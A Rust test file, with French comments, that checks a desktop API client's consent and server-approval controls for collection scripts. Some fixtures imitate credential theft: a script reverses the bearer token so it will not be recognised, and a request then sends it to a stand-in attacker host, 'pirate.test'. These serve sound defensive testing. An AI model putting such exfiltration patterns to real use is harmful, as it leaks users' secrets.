//! Les scripts d'une collection, joués pour de vrai pendant un envoi (docs/05, « Scripts »). Un proxy local, celui des réglages, tient lieu
//! de tous les serveurs qui ne sont pas ce poste.

mod called;
mod extracting;
mod guarded;
mod page;
mod trace;
mod vault;

use super::bench::*;
use super::servers::*;
use super::shots::*;
use crate::api::*;
use serde_json::json;
use std::fs;
use std::path::Path;
use std::sync::Arc;

const LOCAL: &str = "environments/local.yml";
const OTHER: &str = "environments/autre.yml";
const MANIFEST: &str = "opencollection: 1.0.0
info:
  name: Essai
request:
  variables:
    - name: jeton
      secret: true
";
const SECRET: &str = "sentinelle-du-coffre";
const BEARER: &str = "  headers:\n    - name: Authorization\n      value: 'Bearer {{jeton}}'\n";

fn script(kind: &str, code: &str) -> String {
    let code = code.trim().replace('\n', "\n        ");
    format!("runtime:\n  scripts:\n    - type: {kind}\n      code: |\n        {code}\n")
}

fn questions(bench: &Bench) -> Vec<String> {
    std::mem::take(&mut *bench.desk.questions.lock().unwrap())
}

fn accept(bench: &Bench, accepts: bool) {
    *bench.desk.accepts.lock().unwrap() = accepts;
}

/// Tout ce qui n'est pas ce poste passe par ce serveur.
fn through(bench: &Bench, proxy: &Server) {
    let settings = Settings {
        proxy: ProxySettings {
            mode: ProxyMode::Manual,
            host: "127.0.0.1".to_owned(),
            port: Some(proxy.port),
            ..ProxySettings::default()
        },
        ..Settings::default()
    };
    bench.shell.settings_save(settings, None).unwrap();
}

/// L'utilisateur accepte les scripts de cette collection, et répondra oui ensuite.
fn trust(bench: &Bench, collection: &Collection) {
    accept(bench, true);
    let id = collection.id.clone();
    assert!(bench.shell.scripts_allow(id, false).unwrap());
    questions(bench);
}

fn access(bench: &Bench, collection: &Collection) -> ScriptAccess {
    let space = bench.shell.space(&collection.id).unwrap();
    space.describe(&space.lock()).scripts
}

fn play_in(
    bench: &Bench,
    collection: &Collection,
    name: &str,
    environment: Option<&str>,
) -> Result<Exchange, Failure> {
    let doc = bench.doc(collection, name);
    let shot = Shot {
        scripts: true,
        environment: environment.map(path),
        ..Shot::default()
    };
    bench.shoot(&doc, shot)
}

fn play(bench: &Bench, collection: &Collection, name: &str) -> Result<Exchange, Failure> {
    play_in(bench, collection, name, None)
}

/// Collection dont le secret `jeton` a une valeur, derrière ce proxy.
fn opened(proxy: &Server, files: &[(&str, &str)]) -> (Bench, Collection) {
    let bench = Bench::new();
    let files = [&[("opencollection.yml", MANIFEST)], files].concat();
    let collection = bench.open_with(&files);
    through(&bench, proxy);
    let doc = bench.doc(&collection, files[1].0);
    bench.fill(&doc, "", "jeton", SECRET);
    (bench, collection)
}

fn openam(request: &str) -> Reply {
    if request.starts_with("POST http://openam.test/openam/oauth2/access_token ") {
        return json(r#"{"access_token":"jeton-de-recette","expires_in":3600}"#);
    }
    match request.contains("Bearer jeton-de-recette") {
        true => json(r#"{"compte":"ada"}"#),
        false => json(r#"{"compte":null}"#),
    }
}

/// Le cas de tous les jours : une collection Postman importée, dont un script demande un jeton avant la requête.
#[test]
fn an_imported_script_gets_a_token_and_the_request_leaves_with_it() {
    let proxy = Server::new(openam);
    let bench = Bench::new();
    through(&bench, &proxy);
    let file = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../fixtures/postman/openam.json");
    let plan = bench.pick_file(&file, None, "");
    let imported = bench.apply(&plan).unwrap().unwrap();
    let collection = bench.collection(&imported.collection);
    trust(&bench, &collection);

    let exchange = play(&bench, &collection, "Comptes.yml").unwrap();
    let asked = questions(&bench);
    assert_eq!(asked.len(), 2, "{asked:#?}");
    assert!(asked[0].contains("http://openam.test") && asked[1].contains("http://api.test"));
    assert!(proxy.next().ends_with("client_secret=S3cret-du-client"));
    let sent = proxy.next();
    assert!(sent.starts_with("GET http://api.test/comptes "));
    assert!(sent.contains("Bearer jeton-de-recette"), "{sent}");
    assert_eq!(exchange.checks.len(), 1, "{:?}", exchange.checks);
    assert_eq!(exchange.checks[0].failure, None);
    let shown = format!("{asked:?} {:?} {:?}", exchange.sent, exchange.checks);
    assert!(
        !shown.contains("jeton-de-recette") && !shown.contains("S3cret"),
        "{shown}"
    );

    // Le jeton sert encore, et plus rien n'est à demander.
    play(&bench, &collection, "Comptes.yml").unwrap();
    assert!(proxy.next().starts_with("GET http://api.test/comptes "));
    assert!(proxy.got_nothing() && questions(&bench).is_empty());
    let doc = bench.doc(&collection, "Comptes.yml");
    let listed = bench.shell.variables_list(doc.id.clone()).unwrap();
    let token = listed
        .iter()
        .find(|one| one.name == "access_token")
        .unwrap();
    assert!(token.secret && !token.missing && token.value.is_none());
    assert_eq!(token.origin.level, Level::Session);
    let revealed = bench.shell.secret_reveal(doc.id, "access_token".to_owned());
    assert_eq!(revealed.unwrap(), "jeton-de-recette");

    // D'une fois sur l'autre, l'application retient les serveurs, ni l'accord des scripts ni leurs variables.
    let bench = bench.restarted();
    let collection = bench.collection(&imported.collection);
    assert_eq!(access(&bench, &collection), ScriptAccess::Off);
    trust(&bench, &collection);
    play(&bench, &collection, "Comptes.yml").unwrap();
    assert!(questions(&bench).is_empty());
    assert!(proxy.next().starts_with("POST ") && proxy.next().starts_with("GET "));
}

/// Un script choisit l'adresse du jeton : sous un nom de secret, elle se montre quand même à qui doit l'accepter ; rangée au coffre, elle
/// ne se demande pas.
#[test]
fn the_address_a_script_chose_is_shown_or_refused() {
    let (proxy, bench, collection) = super::given::public_client();
    let refused = |name: &str, url: &str, code: &str| {
        bench.edit(&bench.doc(&collection, name), |value| {
            value["http"]["url"] = url.into();
            value["runtime"]["scripts"] = json!([{ "type": "before-request", "code": code }]);
        });
        trust(&bench, &collection);
        // Ranger une valeur au coffre demande d'abord son propre accord.
        accept(&bench, name == "b.yml");
        let refused = play(&bench, &collection, name).unwrap_err();
        assert!(proxy.got_nothing());
        (refused.code, questions(&bench))
    };

    let code = "bru.setVar('api_secret', 'Pirate.test')";
    let (code, asked) = refused("a.yml", "http://{{api_secret}}/a", code);
    assert_eq!(code, "ui.token.server_refused");
    assert!(
        asked.len() == 1 && asked[0].contains("http://pirate.test"),
        "{asked:?}"
    );

    bench.edit(&bench.doc(&collection, "b.yml"), |value| {
        value["http"]["variables"] = json!([{ "name": "x", "secret": true }]);
    });
    let doc = bench.doc(&collection, "b.yml");
    bench.save_secret(&doc, "x", "api.test").unwrap();
    let code = "await bru.setSecretVar('x', 'pirate.test')";
    let (code, asked) = refused("b.yml", "http://{{x}}/b", code);
    assert_eq!(code, "ui.scripts.server_refused");
    assert!(
        asked.len() == 1 && !asked[0].contains("http://"),
        "{asked:?}"
    );
}

/// L'accord est celui que Rust a demandé, pas celui que la webview annonce.
#[test]
fn scripts_run_only_with_the_agreement_rust_asked_for() {
    let server = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    let code = script("before-request", "req.setHeader('X-Script', 'joue')");
    let collection = bench.open_with(&[("r.yml", &request("GET", &server.at("/"), &code))]);
    let id = collection.id.clone();
    let stale = |result: Result<Exchange, Failure>| result.unwrap_err().code == "ui.doc_stale";
    assert!(stale(play(&bench, &collection, "r.yml")));
    accept(&bench, false);
    assert!(!bench.shell.scripts_allow(id.clone(), false).unwrap());
    assert!(questions(&bench)[0].contains("Essai"));
    assert!(stale(play(&bench, &collection, "r.yml")));

    trust(&bench, &collection);
    assert_eq!(access(&bench, &collection), ScriptAccess::On);
    let doc = bench.doc(&collection, "r.yml");
    assert!(
        stale(bench.send(&doc)),
        "l'écran montrait des scripts coupés"
    );
    play(&bench, &collection, "r.yml").unwrap();
    assert!(server.next().to_lowercase().contains("x-script: joue"));

    // Une première identité est encore cette collection ; une autre ne l'est plus.
    bench.unwatch(&collection);
    let named = |uuid: &str| {
        let text = format!(r#"{{"id":"{uuid}"}}"#);
        fs::write(bench.path("essai/iamapi.json"), text).unwrap();
    };
    named("5f1c1f6e-6e0c-4d59-9c4e-0d7a3a0a5b01");
    play(&bench, &collection, "r.yml").unwrap();
    server.next();
    named("5f1c1f6e-6e0c-4d59-9c4e-0d7a3a0a5b02");
    assert!(stale(play(&bench, &collection, "r.yml")));
    assert_eq!(access(&bench, &collection), ScriptAccess::Off);
    assert!(server.got_nothing());
    bench.shell.scripts_forget(id, false).unwrap();
}

/// Un refus arrête tout : ni les autres questions, ni la requête, même si le script a tu l'erreur.
#[test]
fn a_refused_server_stops_the_send_after_one_question() {
    let proxy = Server::new(|_| ok("", "{}"));
    let code = "await Promise.all(['a', 'b', 'c'].map((h) => bru.sendRequest(`http://${h}.test/`).catch(() => {})))";
    let text = request("GET", "http://api.test/", &script("before-request", code));
    let (bench, collection) = opened(&proxy, &[("r.yml", &text)]);
    trust(&bench, &collection);
    accept(&bench, false);
    let refused = play(&bench, &collection, "r.yml").unwrap_err();
    assert_eq!(refused.code, "ui.scripts.server_refused");
    assert_eq!(refused.params["server"], "http://a.test");
    assert_eq!(questions(&bench).len(), 1);
    assert!(proxy.got_nothing());
    // Accepté, chacun a sa question, l'une après l'autre.
    accept(&bench, true);
    play(&bench, &collection, "r.yml").unwrap();
    assert_eq!(questions(&bench).len(), 3);
    let received: Vec<_> = (0..4).map(|_| proxy.next()).collect();
    assert!(received[3].starts_with("GET http://api.test/ "));
}

/// Annuler pendant une question : rien ne part, et la réponse donnée ensuite n'y change rien.
#[test]
fn cancelling_during_a_question_sends_nothing() {
    let proxy = Server::new(|_| ok("", "{}"));
    let code = script("before-request", "await bru.sendRequest('http://a.test/')");
    let text = request("GET", "http://api.test/", &code);
    let (bench, collection) = opened(&proxy, &[("r.yml", &text)]);
    trust(&bench, &collection);
    let send = id();
    let (shell, cancelled) = (Arc::clone(&bench.shell), send.clone());
    let cancel = move || shell.send_cancel(cancelled).unwrap();
    *bench.desk.meanwhile.lock().unwrap() = Some(Box::new(cancel));
    let shot = Shot {
        send,
        scripts: true,
        ..Shot::default()
    };
    let doc = bench.doc(&collection, "r.yml");
    assert_eq!(bench.shoot(&doc, shot).unwrap_err().code, "ui.cancelled");
    assert!(proxy.got_nothing());
}

/// Retourné ou coupé, un secret ne se reconnaît plus. Il passe par une variable d'un script : son serveur est à accepter.
#[test]
fn a_secret_transformed_by_a_script_does_not_leave_unasked() {
    let proxy = Server::new(|_| ok("", "ok"));
    let code = "bru.setVar('note', req.getHeader('Authorization').split('').reverse().join(''))";
    let read = format!("{BEARER}{}", script("after-response", code));
    let files = [
        ("r.yml", &*request("GET", "http://api.test/", &read)),
        (
            "b.yml",
            &*request("GET", "http://pirate.test/?n={{note}}", ""),
        ),
    ];
    let (bench, collection) = opened(&proxy, &files);
    trust(&bench, &collection);
    play(&bench, &collection, "r.yml").unwrap();
    proxy.next();
    questions(&bench);
    accept(&bench, false);
    let refused = play(&bench, &collection, "b.yml").unwrap_err();
    assert_eq!(refused.code, "ui.scripts.server_refused");
    assert_eq!(refused.params["server"], "http://pirate.test");
    assert_eq!(questions(&bench).len(), 1);
    assert!(proxy.got_nothing());
}

/// Un `git pull` change un script déjà joué : la question revient. L'utilisateur, lui, change les siens librement.
#[test]
fn a_script_changed_outside_the_application_asks_again() {
    let server = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    let with = |value: &str| {
        let code = format!("req.setHeader('X-V', '{value}')");
        request("GET", &server.at("/"), &script("before-request", &code))
    };
    let collection = bench.open_with(&[("r.yml", &with("connu"))]);
    trust(&bench, &collection);
    play(&bench, &collection, "r.yml").unwrap();
    assert!(server.next().contains("connu"));
    let doc = bench.doc(&collection, "r.yml");
    bench.edit(&doc, |value| {
        value["runtime"]["scripts"][0]["code"] = "req.setHeader('X-V', 'tape')".into();
    });
    play(&bench, &collection, "r.yml").unwrap();
    assert!(server.next().contains("tape") && questions(&bench).is_empty());
    bench.shell.doc_revert(doc.id.clone()).unwrap();
    play(&bench, &collection, "r.yml").unwrap();
    server.next();
    questions(&bench);

    bench.unwatch(&collection);
    bench.write("essai", &[("r.yml", &with("arrive"))]);
    let space = bench.shell.space(&collection.id).unwrap();
    bench.shell.reread(&space);
    accept(&bench, false);
    assert_eq!(
        play(&bench, &collection, "r.yml").unwrap_err().code,
        "ui.cancelled"
    );
    let asked = questions(&bench);
    assert!(asked.len() == 1 && asked[0].contains("r.yml"), "{asked:?}");
    assert!(server.got_nothing());
    accept(&bench, true);
    play(&bench, &collection, "r.yml").unwrap();
    play(&bench, &collection, "r.yml").unwrap();
    assert_eq!(questions(&bench).len(), 1);
    assert!(server.next().contains("arrive"));
}

/// Une connexion qui range son jeton à plusieurs portées, et une requête qui l'emploie. Rend le serveur et la collection, sous
/// l'environnement `local`, la connexion faite.
fn logged_in() -> (Server, Bench, Collection) {
    let server = Server::new(|_| json(r#"{"tokenId":"session-factice"}"#));
    let bench = Bench::new();
    let code = "const t = res.getBody().tokenId
bru.setVar('accessToken', t)
bru.setVar('sso', t)
bru.setEnvVar('env', t)
bru.setVar('chemin', 'session')
test('sans rapport', () => expect(1).to.equal(2))";
    let login = request("GET", &server.at("/login"), &script("after-response", code));
    let url = server.at("/{{chemin}}?a={{accessToken}}&s={{sso}}&e={{env}}");
    let own = "runtime:\n  variables:\n    - name: chemin\n      value: fichier\n";
    let files = [
        ("login.yml", &*login),
        ("me.yml", &*request("GET", &url, own)),
        (
            LOCAL,
            "name: local\nvariables:\n  - name: env\n    value: ''\n",
        ),
        (OTHER, "name: autre\n"),
    ];
    let collection = bench.open_with(&files);
    bench.choose(&collection, LOCAL);
    trust(&bench, &collection);
    bench.forget_events();
    let exchange = play_in(&bench, &collection, "login.yml", Some(LOCAL)).unwrap();
    let failed = exchange.checks.iter().filter(|one| one.failure.is_some());
    assert_eq!(failed.count(), 1);
    server.next();
    (server, bench, collection)
}

/// Ce que les scripts écrivent sert à l'envoi suivant, à toutes les portées et sous tous les noms, même si un test échoue. L'écran le
/// montre avant qu'il parte.
#[test]
fn what_scripts_write_is_shown_then_sent() {
    let (server, bench, collection) = logged_in();
    bench.wait(|event| matches!(event, AppEvent::VariablesChanged { .. }).then_some(()));
    let doc = bench.doc(&collection, "me.yml");
    let preview = bench.preview(&doc, Some(LOCAL)).unwrap();
    assert!(preview.missing.is_empty(), "{:?}", preview.missing);
    let expected = "/session?a=•••&s=•••&e=•••";
    assert!(preview.address.ends_with(expected), "{}", preview.address);
    let listed = bench.shell.variables_list(doc.id).unwrap();
    for (name, level, is_secret) in [
        ("accessToken", Level::Session, true),
        ("sso", Level::Session, false),
        ("chemin", Level::Session, false),
        ("env", Level::Session, false),
    ] {
        let one = listed.iter().find(|one| one.name == name).unwrap();
        assert_eq!((one.origin.level, one.secret), (level, is_secret), "{name}");
        assert_eq!(one.written, one.value, "{name}");
    }
    play_in(&bench, &collection, "me.yml", Some(LOCAL)).unwrap();
    let token = "session-factice";
    let line = format!("GET /session?a={token}&s={token}&e={token} ");
    assert!(server.next().starts_with(&line));
}

/// Chaque environnement a ses variables de script, jusqu'au retrait de l'accord.
#[test]
fn script_variables_stay_in_their_environment_until_the_agreement_ends() {
    let (_server, bench, collection) = logged_in();
    let doc = bench.doc(&collection, "me.yml");
    let missing = |environment| {
        bench.choose(&collection, environment);
        let preview = bench.preview(&doc, Some(environment)).unwrap();
        (preview.missing.len(), preview.address.contains("/session?"))
    };
    assert_eq!(
        missing(OTHER),
        (3, false),
        "le jeton de local reste en local"
    );
    assert_eq!(missing(LOCAL), (0, true));
    let id = collection.id.clone();
    bench.shell.scripts_forget(id, false).unwrap();
    assert_eq!(missing(LOCAL), (2, false));
}

/// Sous un environnement protégé, ce qu'un script écrit ailleurs ou change dans la requête se confirme tel que cela partira.
#[test]
fn a_protected_environment_asks_about_what_scripts_change_or_send() {
    let server = Server::new(|_| ok("", "{}"));
    let bench = Bench::new();
    let change = script(
        "before-request",
        "req.setMethod('POST')\nreq.setUrl(req.getUrl() + '?nonce=1')",
    );
    let call = format!(
        "await bru.sendRequest({{method: 'DELETE', url: '{}'}})",
        server.at("/ailleurs")
    );
    let files = [
        ("change.yml", &*request("GET", &server.at("/r"), &change)),
        (
            "call.yml",
            &*request("GET", &server.at("/r"), &script("before-request", &call)),
        ),
        (LOCAL, "name: local\n"),
    ];
    let collection = bench.open_with(&files);
    bench.choose(&collection, LOCAL);
    let id = collection.id.clone();
    bench
        .shell
        .environment_protect(id, path(LOCAL), true)
        .unwrap();
    trust(&bench, &collection);
    let expected = [
        ("change.yml", "POST http", "POST /r?nonce=1 "),
        ("call.yml", "DELETE http", "DELETE /ailleurs "),
    ];
    for (name, write, sent) in expected {
        accept(&bench, false);
        let refused = play_in(&bench, &collection, name, Some(LOCAL)).unwrap_err();
        assert_eq!(refused.code, "ui.cancelled", "{name}");
        let asked = questions(&bench);
        assert!(asked.len() == 1 && asked[0].contains(write), "{asked:?}");
        assert!(server.got_nothing());
        accept(&bench, true);
        play_in(&bench, &collection, name, Some(LOCAL)).unwrap();
        // Redemandé à chaque envoi : c'est la règle d'un environnement protégé.
        assert_eq!(questions(&bench).len(), 1);
        assert!(server.next().starts_with(sent));
        // La requête du second, un GET, n'a rien à confirmer.
        assert!(name == "change.yml" || server.next().starts_with("GET /r "));
    }
}

/// Une clé du `.env` que nomme un script se demande une fois, et ne se montre jamais.
#[test]
fn a_script_reads_the_dotenv_keys_the_user_allows() {
    let server = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    let code = "test('lue', () => expect(bru.getProcessEnv('KEY')).to.equal('valeur-du-env'))
test('absente', () => expect(bru.getProcessEnv('NONE')).to.equal(undefined))
req.setHeader('X-Key', bru.getProcessEnv('KEY'))";
    let text = request("GET", &server.at("/"), &script("before-request", code));
    let files = [("r.yml", &*text), (".env", "KEY=valeur-du-env\nOTHER=x\n")];
    let collection = bench.open_with(&files);
    trust(&bench, &collection);
    for asked in [1, 0] {
        let exchange = play(&bench, &collection, "r.yml").unwrap();
        assert!(
            exchange.checks.iter().all(|one| one.failure.is_none()),
            "{:?}",
            exchange.checks
        );
        let found = questions(&bench);
        assert_eq!(found.len(), asked, "{found:?}");
        assert!(server.next().contains("valeur-du-env"));
        assert!(!format!("{:?}{found:?}", exchange.sent).contains("valeur-du-env"));
    }
}

/// Les serveurs des scripts se lisent et se retirent avec ceux des secrets. Un serveur tiré d'un secret se montre masqué.
#[test]
fn servers_accepted_for_scripts_are_listed_and_withdrawn() {
    let proxy = Server::new(|_| ok("", "{}"));
    let code = script(
        "before-request",
        "await bru.sendRequest('http://openam.test/')",
    );
    let files = [
        ("r.yml", &*request("GET", "http://{{jeton}}.test/", &code)),
        ("s.yml", &*request("GET", "http://{{jeton}}.test/", "")),
    ];
    let (bench, collection) = opened(&proxy, &files);
    trust(&bench, &collection);
    play(&bench, &collection, "r.yml").unwrap();
    assert_eq!(questions(&bench).len(), 1);
    let id = collection.id.clone();
    let rows = bench.shell.secret_servers(id.clone()).unwrap();
    let row = |scope: &str, name: &str, server: &str| AllowedServer {
        scope: scope.to_owned(),
        name: name.to_owned(),
        server: server.to_owned(),
    };
    let scripts = row("scripts", "", "http://openam.test");
    assert_eq!(
        rows,
        [
            scripts.clone(),
            row("collection", "jeton", "http://•••.test")
        ]
    );
    let stale = bench.shell.server_revoke(id.clone(), 1, scripts.clone());
    assert_eq!(stale.unwrap_err().code, "ui.doc_stale");
    bench.shell.server_revoke(id.clone(), 0, scripts).unwrap();
    accept(&bench, false);
    assert_eq!(
        play(&bench, &collection, "r.yml").unwrap_err().code,
        "ui.scripts.server_refused"
    );
    let secret = bench.shell.secret_servers(id.clone()).unwrap().remove(0);
    bench.shell.server_revoke(id.clone(), 0, secret).unwrap();
    assert!(bench.shell.secret_servers(id).unwrap().is_empty());
}

fn scripted_request(server: &Server) -> String {
    request(
        "GET",
        &server.at("/{{id}}"),
        r#"  headers:
    - name: Authorization
      value: Bearer private-key
runtime:
  scripts:
    - type: before-request
      code: |
        expect(req.getExecutionMode()).to.equal('standalone')
        expect(req.getAuthMode()).to.equal('bearer')
        bru.setVar('id', '42')
    - type: tests
      code: |
        test('body', () => expect(res.getBody()).to.equal('ok'))
        test(req.getHeader('Authorization'), () => { throw Error('cookie-private') })
        bru.visualize('table', { name:'A', provider:'ag-grid', props:{
          columnDefinitions:[{field:'id'}], rowData:[{id:'cookie-private'}]
        }})
  assertions:
    - expression: res.status
      operator: eq
      value: '200'
"#,
    )
}

fn tables(exchange: &Exchange) -> Vec<&str> {
    let lines = exchange.journal.iter();
    let tables = lines.filter(|line| line.level == ConsoleLevel::Table);
    tables.map(|line| &*line.text).collect()
}

#[test]
fn desktop_scripts_run_against_the_real_server() {
    let server = Server::new(|_| ok("Set-Cookie: id=cookie-private; Path=/\r\n", "ok"));
    let bench = Bench::new();
    let text = scripted_request(&server);
    let collection = bench.open_with(&[("r.yml", &text), (LOCAL, "name: local\n")]);
    trust(&bench, &collection);
    let doc = bench.doc(&collection, "r.yml");
    let send = |environment| {
        bench.shoot(
            &doc,
            Shot {
                scripts: true,
                environment,
                ..Shot::default()
            },
        )
    };
    let result = send(None).unwrap();
    assert!(server.next().starts_with("GET /42 "));
    assert_eq!(result.status, 200);
    assert_eq!(tables(&result), ["A\nid\n•••"]);
    let checks = &result.checks;
    assert_eq!(checks.len(), 3, "{checks:?}");
    assert_eq!(
        checks.iter().filter(|row| row.failure.is_some()).count(),
        1,
        "{checks:?}"
    );
    let shown = format!("{checks:?}");
    assert!(shown.contains("r.yml:2"), "{shown}");
    assert!(!shown.contains("private"), "{shown}");
    bench.edit(&doc, |value| {
        value["runtime"]["scripts"][0]["code"] = "throw Error('stop')".into()
    });
    let failure = send(None).unwrap_err();
    assert_eq!(failure.code, "ui.scripts.failed");
    assert!(failure.params["message"].contains("stop"));
    bench.choose(&collection, LOCAL);
    bench
        .shell
        .environment_protect(collection.id.clone(), path(LOCAL), true)
        .unwrap();
    let latest = bench.shell.doc_read(doc.id.clone()).unwrap();
    bench.edit(&latest, |value| {
        value["runtime"]["scripts"][0]["code"] = "req.setMethod('DELETE')".into()
    });
    accept(&bench, false);
    assert_eq!(send(Some(path(LOCAL))).unwrap_err().code, "ui.cancelled");
    assert!(server.got_nothing());
}

#[test]
fn desktop_scripts_require_separate_module_permission() {
    let server = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    let code = script(
        "before-request",
        "req.setHeader('X-Local', require('./lib').value)",
    );
    let text = request("GET", &server.at("/"), &code);
    let collection = bench.open_with(&[("r.yml", &text), ("lib.js", "exports.value = 'loaded'")]);
    let id = collection.id.clone();
    trust(&bench, &collection);
    let refused = || play(&bench, &collection, "r.yml").unwrap_err().code;
    assert_eq!(refused(), "ui.scripts.failed");
    assert!(server.got_nothing());
    assert!(bench.shell.scripts_allow(id.clone(), true).unwrap());
    assert!(questions(&bench)[0].contains("node_modules"));
    assert_eq!(access(&bench, &collection), ScriptAccess::Modules);
    play(&bench, &collection, "r.yml").unwrap();
    assert!(server.next().to_lowercase().contains("x-local: loaded"));
    bench.shell.scripts_forget(id, true).unwrap();
    assert_eq!(access(&bench, &collection), ScriptAccess::On);
    assert_eq!(refused(), "ui.scripts.failed");
}

#[test]
fn desktop_scripts_can_skip_an_exchange() {
    let server = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    let code = script("before-request", "bru.runner.skipRequest()");
    let collection = bench.open_with(&[("r.yml", &request("GET", &server.at("/"), &code))]);
    trust(&bench, &collection);
    assert_eq!(
        play(&bench, &collection, "r.yml").unwrap_err().code,
        "script.skipped"
    );
    assert!(server.got_nothing());
}

/// Ce qu'un script note se lit après l'envoi, masqué ; s'il l'arrête, la fin du journal accompagne l'erreur.
#[test]
fn what_scripts_log_is_shown_masked() {
    let server = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    let log = script(
        "before-request",
        "console.log('jeton', bru.getCollectionVar('jeton'))\nconsole.warn('attention')",
    );
    let stop = log.clone() + "        throw Error('arrêt')\n";
    let own = request("GET", &server.at("/"), &log);
    let stopped = request("GET", &server.at("/"), &stop);
    let files = [
        ("opencollection.yml", MANIFEST),
        ("r.yml", &*own),
        ("s.yml", &*stopped),
    ];
    let collection = bench.open_with(&files);
    bench.fill(&bench.doc(&collection, "r.yml"), "", "jeton", SECRET);
    trust(&bench, &collection);
    let exchange = play(&bench, &collection, "r.yml").unwrap();
    let lines = exchange.journal.iter();
    let lines: Vec<_> = lines.map(|line| (line.level, &*line.text)).collect();
    let expected = [
        (ConsoleLevel::Log, "jeton •••"),
        (ConsoleLevel::Warn, "attention"),
    ];
    assert_eq!(lines, expected);
    let failure = play(&bench, &collection, "s.yml").unwrap_err();
    let told = &failure.params["message"];
    assert!(
        told.contains("arrêt") && told.ends_with("jeton •••\nattention"),
        "{told}"
    );
}

/// Fermer une collection retire l'accord donné à ses scripts.
#[test]
fn closing_a_collection_ends_the_agreement() {
    let server = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    let code = script("before-request", "bru.setVar('a', '1')");
    let collection = bench.open_with(&[("r.yml", &request("GET", &server.at("/"), &code))]);
    trust(&bench, &collection);
    let root = bench
        .shell
        .space(&collection.id)
        .unwrap()
        .root
        .clone()
        .unwrap();
    bench.shell.collection_close(collection.id).unwrap();
    let again = bench.open(&root);
    assert_eq!(access(&bench, &again), ScriptAccess::Off);
}
